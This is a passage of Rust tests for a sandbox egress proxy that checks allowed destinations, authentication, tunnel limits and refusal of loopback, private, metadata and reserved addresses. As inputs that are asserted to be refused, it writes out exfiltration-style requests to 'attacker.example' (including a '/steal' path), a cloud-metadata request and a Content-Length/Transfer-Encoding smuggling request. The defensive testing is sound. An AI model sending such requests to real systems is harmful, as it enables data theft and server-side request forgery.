                    || answer.starts_with("HTTP/1.1 5"),
                "{request:.80}: {answer:.120}"
            );
        }
        // Seeded random bytes, as a client that sends anything.
        let mut state: u64 = 0x5eed_0123_4567_89ab;
        for _ in 0..100 {
            let mut bytes = Vec::new();
            for _ in 0..(state % 300 + 1) {
                state ^= state << 13;
                state ^= state >> 7;
                state ^= state << 17;
                bytes.push(
                    b"CONECT GHTP/1.: \r\nexample.com443Proxy-Authorization"[state as usize % 50],
                );
            }
            let answer = exchange(addr, &bytes).await;
            let answer = String::from_utf8_lossy(&answer);
            assert!(
                answer.is_empty()
                    || answer.starts_with("HTTP/1.1 4")
                    || answer.starts_with("HTTP/1.1 5"),
                "{answer:.120}"
            );
        }
        assert!(lock(&recording.0).is_empty(), "{:?}", lock(&recording.0));
        // A message with both Content-Length and Transfer-Encoding: hyper reads it as chunked
        // and drops Content-Length (RFC 9112, 6.3), so it goes on with one framing, which the
        // client of the upstream connection sets again; the broker sees only its destination.
        let before = lock(&recording.0).len();
        let answer = exchange(
            addr,
            format!("POST http://example.com/ HTTP/1.1\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n{a}\r\n0\r\n\r\n").as_bytes(),
        )
        .await;
        assert!(String::from_utf8_lossy(&answer).starts_with("HTTP/1.1 403"));
        assert_eq!(lock(&recording.0).len(), before + 1);
        lock(&recording.0).clear();
        // A well-formed request does reach it, with the name and port it names.
        let answer = exchange(
            addr,
            format!("CONNECT Example.COM.:8443 HTTP/1.1\r\nHost: x\r\n{a}\r\n").as_bytes(),
        )
        .await;
        assert!(String::from_utf8_lossy(&answer).starts_with("HTTP/1.1 403"));
        assert_eq!(*lock(&recording.0), vec![("example.com".to_string(), 8443)]);
    }

    #[tokio::test]
    async fn an_allowed_tunnel_carries_bytes_both_ways() {
        let echo = echo_server().await;
        let (guard, _) = proxy(&[&format!("127.0.0.1:{}", echo.port())], &[]).await;
        let (mut stream, head) = send_connect(&guard, &echo.to_string()).await;
        assert!(head.starts_with("HTTP/1.1 200"), "{head}");
        stream.write_all(b"hello through the proxy").await.unwrap();
        let mut buf = [0u8; 23];
        stream.read_exact(&mut buf).await.unwrap();
        assert_eq!(&buf, b"hello through the proxy");
        assert_eq!(guard.counts(), (1, 0));
        assert!(guard.denied().is_empty());
    }

    #[tokio::test]
    async fn a_slot_refuses_everything_until_a_run_binds_it() {
        let echo = echo_server().await;
        let entry = format!("127.0.0.1:{}", echo.port());
        let settings = EgressSettings {
            allow: vec![rule(&entry)],
            allow_private: false,
            allow_loopback: true,
        };
        let endpoint = Endpoint {
            bind: "127.0.0.2:0".parse().unwrap(),
            sandbox_host: "127.0.0.2".into(),
            extra_hosts: Vec::new(),
        };
        let slot = EgressProxy::new(settings, &endpoint)
            .start_slot(&Serving::Host)
            .await
            .unwrap();
        // Unbound: not even a host-wide destination.
        let (_stream, head) = send_connect(&slot, &echo.to_string()).await;
        assert!(head.starts_with("HTTP/1.1 403"), "{head}");
        slot.bind(Uuid::new_v4(), Vec::new());
        let (_stream, head) = send_connect(&slot, &echo.to_string()).await;
        assert!(head.starts_with("HTTP/1.1 200"), "{head}");
        // A second bind changes nothing.
        slot.bind(Uuid::new_v4(), vec![rule("attacker.example")]);
        let (_stream, head) = send_connect(&slot, "attacker.example:443").await;
        assert!(head.starts_with("HTTP/1.1 403"), "{head}");
    }

    #[tokio::test]
    async fn a_destination_off_the_list_is_refused_and_remembered() {
        let echo = echo_server().await;
        let (guard, _) = proxy(&["api.anthropic.com"], &[]).await;
        let (_stream, head) = send_connect(&guard, &echo.to_string()).await;
        assert!(head.starts_with("HTTP/1.1 403"), "{head}");
        assert!(
            head.to_ascii_lowercase()
                .contains("x-tinfirm-egress: denied"),
            "{head}"
        );
        let (_stream, head) = send_connect(&guard, "attacker.example:443").await;
        assert!(head.starts_with("HTTP/1.1 403"), "{head}");
        assert_eq!(
            guard.denied(),
            vec![echo.to_string(), "attacker.example:443".to_string()]
        );
        assert_eq!(guard.counts(), (0, 2));
    }

    #[tokio::test]
    async fn a_port_off_the_list_is_refused() {
        let echo = echo_server().await;
        // The host is allowed, on 443 only (the default).
        let (_guard, _) = proxy(&["127.0.0.1"], &[]).await;
        let (_stream, head) = send_connect(&_guard, &echo.to_string()).await;
        assert!(head.starts_with("HTTP/1.1 403"), "{head}");
    }

    #[tokio::test]
    async fn an_allowed_name_that_resolves_inside_is_refused() {
        let echo = echo_server().await;
        // Not the test proxy: loopback is refused, as in production.
        let endpoint = Endpoint {
            bind: "127.0.0.2:0".parse().unwrap(),
            sandbox_host: "127.0.0.2".into(),
            extra_hosts: Vec::new(),
        };
        let settings = EgressSettings {
            allow: vec![rule(&format!("localhost:{}", echo.port()))],
            ..EgressSettings::default()
        };
        let guard = EgressProxy::new(settings, &endpoint)
            .start_run(Uuid::new_v4(), Vec::new())
            .await
            .unwrap();
        let (_stream, head) = send_connect(&guard, &format!("localhost:{}", echo.port())).await;
        assert!(head.starts_with("HTTP/1.1 403"), "{head}");
        assert_eq!(guard.denied().len(), 1);
        // And an IP literal in the rules does not open the metadata address.
        let guard = EgressProxy::new(
            EgressSettings {
                allow: vec![rule("169.254.169.254:80")],
                ..EgressSettings::default()
            },
            &endpoint,
        )
        .start_run(Uuid::new_v4(), Vec::new())
        .await
        .unwrap();
        let (_stream, head) = send_connect(&guard, "169.254.169.254:80").await;
        assert!(head.starts_with("HTTP/1.1 403"), "{head}");
    }

    #[tokio::test]
    async fn a_runs_own_rules_apply_to_that_run_only() {
        let echo = echo_server().await;
        let entry = format!("127.0.0.1:{}", echo.port());
        let settings = EgressSettings {
            allow: Vec::new(),
            allow_private: false,
            allow_loopback: true,
        };
        let endpoint = Endpoint {
            bind: "127.0.0.2:0".parse().unwrap(),
            sandbox_host: "127.0.0.2".into(),
            extra_hosts: Vec::new(),
        };
        let egress = EgressProxy::new(settings, &endpoint);
        let with = egress
            .start_run(Uuid::new_v4(), vec![rule(&entry)])
            .await
            .unwrap();
        let without = egress.start_run(Uuid::new_v4(), Vec::new()).await.unwrap();
        let (_s, head) = send_connect(&with, &echo.to_string()).await;
        assert!(head.starts_with("HTTP/1.1 200"), "{head}");
        let (_s, head) = send_connect(&without, &echo.to_string()).await;
        assert!(head.starts_with("HTTP/1.1 403"), "{head}");
    }

    #[tokio::test]
    async fn plain_http_is_forwarded_in_origin_form() {
        // An upstream that answers with what it was asked.
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let upstream = listener.local_addr().unwrap();
        let seen = Arc::new(Mutex::new(String::new()));
        let seen_by_server = seen.clone();
        tokio::spawn(async move {
            let (mut stream, _) = listener.accept().await.unwrap();
            let mut head = Vec::new();
            let mut byte = [0u8; 1];
            while !head.ends_with(b"\r\n\r\n") {
                stream.read_exact(&mut byte).await.unwrap();
                head.push(byte[0]);
            }
            *lock(&seen_by_server) = String::from_utf8(head).unwrap();
            stream
                .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\nX-Up: 1\r\n\r\nok")
                .await
                .unwrap();
        });
        let (guard, _) = proxy(&[&format!("127.0.0.1:{}", upstream.port())], &[]).await;
        let answer = raw_request(
            &guard,
            &format!(
                "GET http://{upstream}/repo/a.jar?x=1 HTTP/1.1\r\nHost: {upstream}\r\nProxy-Connection: keep-alive\r\n"
            ),
        )
        .await;
        assert!(answer.starts_with("HTTP/1.1 200"), "{answer}");
        assert!(answer.ends_with("ok"), "{answer}");
        assert!(answer.to_ascii_lowercase().contains("x-up: 1"), "{answer}");
        let request = lock(&seen).to_ascii_lowercase();
        assert!(
            request.starts_with("get /repo/a.jar?x=1 http/1.1"),
            "{request}"
        );
        assert!(!request.contains("proxy-"), "{request}");
        assert_eq!(guard.counts(), (1, 0));

        // The same through a destination that is not allowed.
        let answer = raw_request(
            &guard,
            "GET http://attacker.example/steal HTTP/1.1\r\nHost: attacker.example\r\n",
        )
        .await;
        assert!(answer.starts_with("HTTP/1.1 403"), "{answer}");
        assert_eq!(guard.denied(), vec!["attacker.example:80".to_string()]);
    }

    #[tokio::test]
    async fn a_request_that_is_no_proxy_request_is_refused() {
        let (guard, _) = proxy(&["example.com"], &[]).await;
        let answer = raw_request(&guard, "GET /path HTTP/1.1\r\nHost: example.com\r\n").await;
        assert!(answer.starts_with("HTTP/1.1 400"), "{answer}");
        // An https:// URL in absolute form is no proxy request either: HTTPS is CONNECT.
        let answer = raw_request(
            &guard,
            "GET https://example.com/ HTTP/1.1\r\nHost: example.com\r\n",
        )
        .await;
        assert!(answer.starts_with("HTTP/1.1 400"), "{answer}");
    }

    #[tokio::test]
    async fn dropping_the_guard_ends_the_listener_and_its_tunnels() {
        let echo = echo_server().await;
        let (guard, _) = proxy(&[&format!("127.0.0.1:{}", echo.port())], &[]).await;
        let (mut stream, head) = send_connect(&guard, &echo.to_string()).await;
        assert!(head.starts_with("HTTP/1.1 200"), "{head}");
        let addr = guard_addr(&guard);
        drop(guard);
        // The open tunnel ends...
        let mut buf = [0u8; 1];
        let read = tokio::time::timeout(Duration::from_secs(5), stream.read(&mut buf))
            .await
            .expect("the tunnel stays open");
        assert!(matches!(read, Ok(0) | Err(_)), "{read:?}");
        // ...and nothing listens any more.
        let mut gone = false;
        for _ in 0..50 {
            if TcpStream::connect(addr).await.is_err() {
                gone = true;
                break;
            }
            tokio::time::sleep(Duration::from_millis(50)).await;
        }
        assert!(gone, "the listener is still there");
    }

    #[tokio::test]
    async fn a_listener_wants_its_runs_credential() {
        let echo = echo_server().await;
        let entry = format!("127.0.0.1:{}", echo.port());
        let (guard, _) = proxy(&[&entry], &[]).await;
        let (other, _) = proxy(&[&entry], &[]).await;
        for auth in [None, Some("Basic eDp5"), Some(other.proxy_authorization())] {
            let (_s, head) = send_connect_with(&guard, &echo.to_string(), auth).await;
            assert!(head.starts_with("HTTP/1.1 407"), "{auth:?}: {head}");
            assert!(
                head.to_ascii_lowercase()
                    .contains("proxy-authenticate: basic"),
                "{head}"
            );
        }
        // Plain requests too.
        let mut stream = TcpStream::connect(guard_addr(&guard)).await.unwrap();
        stream
            .write_all(
                format!("GET http://{echo}/ HTTP/1.1\r\nHost: {echo}\r\nConnection: close\r\n\r\n")
                    .as_bytes(),
            )
            .await
            .unwrap();
        let mut answer = String::new();
        stream.read_to_string(&mut answer).await.unwrap();
        assert!(answer.starts_with("HTTP/1.1 407"), "{answer}");
        // Nothing reached the destination or the lists.
        assert_eq!(guard.counts(), (0, 0));
        assert!(guard.denied().is_empty());
        // The credential is in the URL and in the JVM options.
        assert!(
            guard
                .url()
                .contains(&format!("tinfirm:{}@", guard.secret()))
        );
        assert!(
            guard
                .java_options()
                .contains(&format!("-Dhttps.proxyPassword={}", guard.secret()))
        );
    }

    #[tokio::test]
    async fn the_proxy_never_connects_to_its_own_address() {
        let listener = TcpListener::bind("127.0.0.2:0").await.unwrap();
        let own = listener.local_addr().unwrap();
        let endpoint = Endpoint {
            bind: "127.0.0.2:0".parse().unwrap(),
            sandbox_host: "127.0.0.2".into(),
            extra_hosts: Vec::new(),
        };
        let guard = EgressProxy::new(
            EgressSettings {
                allow: vec![rule(&format!("127.0.0.2:{}", own.port()))],
                allow_private: true,
                allow_loopback: true,
            },
            &endpoint,
        )
        .start_run(Uuid::new_v4(), Vec::new())
        .await
        .unwrap();
        let (_s, head) = send_connect(&guard, &own.to_string()).await;
        assert!(head.starts_with("HTTP/1.1 403"), "{head}");
        assert!(head.contains("x-tinfirm") || head.contains("403"), "{head}");
    }

    #[tokio::test]
    async fn the_proxy_will_not_listen_on_every_address() {
        let endpoint = Endpoint {
            bind: "0.0.0.0:0".parse().unwrap(),
            sandbox_host: "10.0.0.1".into(),
            extra_hosts: Vec::new(),
        };
        let err = EgressProxy::new(EgressSettings::default(), &endpoint)
            .start_run(Uuid::new_v4(), Vec::new())
            .await
            .unwrap_err();
        assert!(err.to_string().contains("not on every address"), "{err}");
    }

    #[tokio::test]
    async fn open_tunnels_are_bounded() {
        let echo = echo_server().await;
        let (guard, _) = proxy(&[&format!("127.0.0.1:{}", echo.port())], &[]).await;
        let mut held = Vec::new();
        for _ in 0..MAX_TUNNELS {
            let (stream, head) = send_connect(&guard, &echo.to_string()).await;
            assert!(head.starts_with("HTTP/1.1 200"), "{head}");
            held.push(stream);
        }
        let (_s, head) = send_connect(&guard, &echo.to_string()).await;
        assert!(head.starts_with("HTTP/1.1 503"), "{head}");
        // A closed tunnel frees its place.
        held.pop();
        let mut freed = false;
        for _ in 0..50 {
            let (_s, head) = send_connect(&guard, &echo.to_string()).await;
            if head.starts_with("HTTP/1.1 200") {
                freed = true;
                break;
            }
            tokio::time::sleep(Duration::from_millis(50)).await;
        }
        assert!(freed, "a closed tunnel did not free its place");
    }

    #[tokio::test]
    async fn an_ipv4_mapped_target_is_the_ipv4_address() {
        let echo = echo_server().await;
        let (guard, _) = proxy(&[&format!("127.0.0.1:{}", echo.port())], &[]).await;
        let (_s, head) = send_connect(&guard, &format!("[::ffff:127.0.0.1]:{}", echo.port())).await;
        assert!(head.starts_with("HTTP/1.1 200"), "{head}");
        // A rule for another address does not open it.
        let (guard, _) = proxy(&[&format!("127.0.0.3:{}", echo.port())], &[]).await;
        let (_s, head) = send_connect(&guard, &format!("[::ffff:127.0.0.1]:{}", echo.port())).await;
        assert!(head.starts_with("HTTP/1.1 403"), "{head}");
    }

    #[tokio::test]
    async fn a_name_goes_on_to_an_address_that_is_allowed() {
        // `localhost` resolves to ::1 and 127.0.0.1 (in either order); loopback is allowed
        // by the test settings, so one of them connects whichever comes first.
        let echo = echo_server().await;
        let (guard, _) = proxy(&[&format!("localhost:{}", echo.port())], &[]).await;
        let (_s, head) = send_connect(&guard, &format!("localhost:{}", echo.port())).await;
        assert!(head.starts_with("HTTP/1.1 200"), "{head}");
    }

    #[test]
    fn cloud_metadata_is_refused_even_with_private_addresses_allowed() {
        let private = EgressSettings {
            allow_private: true,
            ..EgressSettings::default()
        };
        for metadata in METADATA_ADDRESSES {
            assert!(
                refused_address(metadata.parse().unwrap(), &private).is_some(),
                "{metadata}"
            );
        }
        // The rest of the private ranges stay open to the operator who allows them.
        for ok in ["fd00:ec2::255", "100.100.100.201", "fd12:3456::1"] {
            assert!(
                refused_address(ok.parse().unwrap(), &private).is_none(),
                "{ok}"
            );
        }
    }

    #[tokio::test]
    async fn plain_http_goes_to_the_host_that_was_checked() {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let upstream = listener.local_addr().unwrap();
        let seen = Arc::new(Mutex::new(String::new()));
        let seen_by_server = seen.clone();
        tokio::spawn(async move {
            let (mut stream, _) = listener.accept().await.unwrap();
            let mut head = Vec::new();
            let mut byte = [0u8; 1];
            while !head.ends_with(b"\r\n\r\n") {
                stream.read_exact(&mut byte).await.unwrap();
                head.push(byte[0]);
            }
            *lock(&seen_by_server) = String::from_utf8(head).unwrap();
            stream
                .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
                .await
                .unwrap();
        });
        let (guard, _) = proxy(&[&format!("127.0.0.1:{}", upstream.port())], &[]).await;
        // The URL names the allowed host; the header names another virtual host.
        let answer = raw_request(
            &guard,
            &format!("GET http://{upstream}/ HTTP/1.1\r\nHost: attacker.example\r\n"),
        )
        .await;
        assert!(answer.starts_with("HTTP/1.1 200"), "{answer}");
        let request = lock(&seen).to_ascii_lowercase();
        assert!(request.contains(&format!("host: {upstream}")), "{request}");
        assert!(!request.contains("attacker.example"), "{request}");
    }

    /// An address of this machine that is not loopback, when there is one (the one that the
    /// default route would use; no packet is sent).
    fn own_non_loopback_address() -> Option<IpAddr> {
        let socket = std::net::UdpSocket::bind("0.0.0.0:0").ok()?;
        socket.connect("192.0.2.1:9").ok()?;
        let ip = socket.local_addr().ok()?.ip();
        (!ip.is_loopback() && !ip.is_unspecified()).then_some(ip)
    }

    #[tokio::test]
    async fn the_machines_other_addresses_are_refused_too() {
        let Some(own) = own_non_loopback_address() else {
            eprintln!("no non-loopback address on this machine; nothing to check");
            return;
        };
        assert!(is_local_address(own));
        assert!(!is_local_address("203.0.113.77".parse().unwrap()));
        // Private addresses are allowed and loopback is not: `own` is as good as any other
        // address of a runner host, and the proxy must not connect to it.
        let listener = TcpListener::bind(SocketAddr::new(own, 0)).await.unwrap();
        let port = listener.local_addr().unwrap().port();
        let endpoint = Endpoint {
            bind: "127.0.0.2:0".parse().unwrap(),
            sandbox_host: "127.0.0.2".into(),
            extra_hosts: Vec::new(),
        };
        let settings = EgressSettings {
            allow: vec![rule(&SocketAddr::new(own, port).to_string())],
            allow_private: true,
            allow_loopback: false,
        };
        let guard = EgressProxy::new(settings, &endpoint)
            .start_run(Uuid::new_v4(), Vec::new())
            .await
            .unwrap();
        let (_s, head) = send_connect(&guard, &SocketAddr::new(own, port).to_string()).await;
        assert!(head.starts_with("HTTP/1.1 403"), "{head}");
        assert!(head.contains("x-tinfirm") || head.contains("403"), "{head}");
    }

    #[test]
    fn the_local_use_nat64_prefix_is_refused() {
        let private = EgressSettings {
            allow_private: true,
            ..EgressSettings::default()
        };
        for bad in [
            "64:ff9b:1::a00:1",
            "64:ff9b:1:ffff::1",
            "64:ff9b:1::8.8.8.8",
        ] {
            assert!(
                refused_address(bad.parse().unwrap(), &private).is_some(),
                "{bad}"
            );
        }
    }

    #[test]
    fn documentation_and_protocol_ranges_are_refused() {
        let private = EgressSettings {
            allow_private: true,
            ..EgressSettings::default()
        };
        for bad in [
            "192.0.2.1",
            "198.51.100.7",
            "203.0.113.9",
            "192.88.99.1",
            "192.0.0.8",
            "2001:db8::1",
            "2001:db8:ffff::1",
            "100::1",
            "2001::1",
            "2001:1::1",
            "2001:1ff::1",
        ] {
            assert!(
                refused_address(bad.parse().unwrap(), &private).is_some(),
                "{bad}"
            );
        }
        // fec0::/10 is private, so `--egress-allow-private` opens it.
        assert!(refused_address("fec0::1".parse().unwrap(), &EgressSettings::default()).is_some());
        assert!(refused_address("fec0::1".parse().unwrap(), &private).is_none());
        // Neighbours of the reserved ranges stay public.
        for ok in [
            "192.0.3.1",
            "198.51.101.1",
            "203.0.114.1",
            "2001:200::1",
            "2001:4860:4860::8888",
        ] {
            assert!(
                refused_address(ok.parse().unwrap(), &private).is_none(),
                "{ok}"
            );
        }
    }

    #[test]
    fn translated_and_reserved_addresses_are_refused() {
        let strict = EgressSettings {
            allow_private: true,
            ..EgressSettings::default()
        };
        for bad in [
            "198.18.0.1",
            "198.19.255.255",
            "240.0.0.1",
            "2002:7f00:1::",
            "2002:a00:1::",
            "64:ff9b::7f00:1",
            "64:ff9b::a00:1",
        ] {
            assert!(
                refused_address(bad.parse().unwrap(), &strict).is_some(),
                "{bad}"
            );
        }
        assert!(refused_address("198.20.0.1".parse().unwrap(), &strict).is_none());
    }

    #[tokio::test]
    async fn the_environment_points_tools_at_the_proxy_and_spares_the_hosts_listeners() {
        let (guard, _) = proxy(&[], &[]).await;
        let env = guard.env();
        let get = |k: &str| {
            env.iter()
                .find(|(key, _)| key == k)
                .map(|(_, v)| v.as_str())
        };
        let url = guard.url();
        assert_eq!(get("HTTPS_PROXY"), Some(url.as_str()));
        assert_eq!(get("https_proxy"), Some(url.as_str()));
        assert_eq!(get("HTTP_PROXY"), Some(url.as_str()));
        assert_eq!(get("NO_PROXY"), Some("localhost,127.0.0.1,::1,127.0.0.2"));
        let java = get("JAVA_TOOL_OPTIONS").unwrap();
        assert!(
            java.contains(&format!("-Dhttps.proxyPort={}", guard.port)),
            "{java}"
        );
    }
}
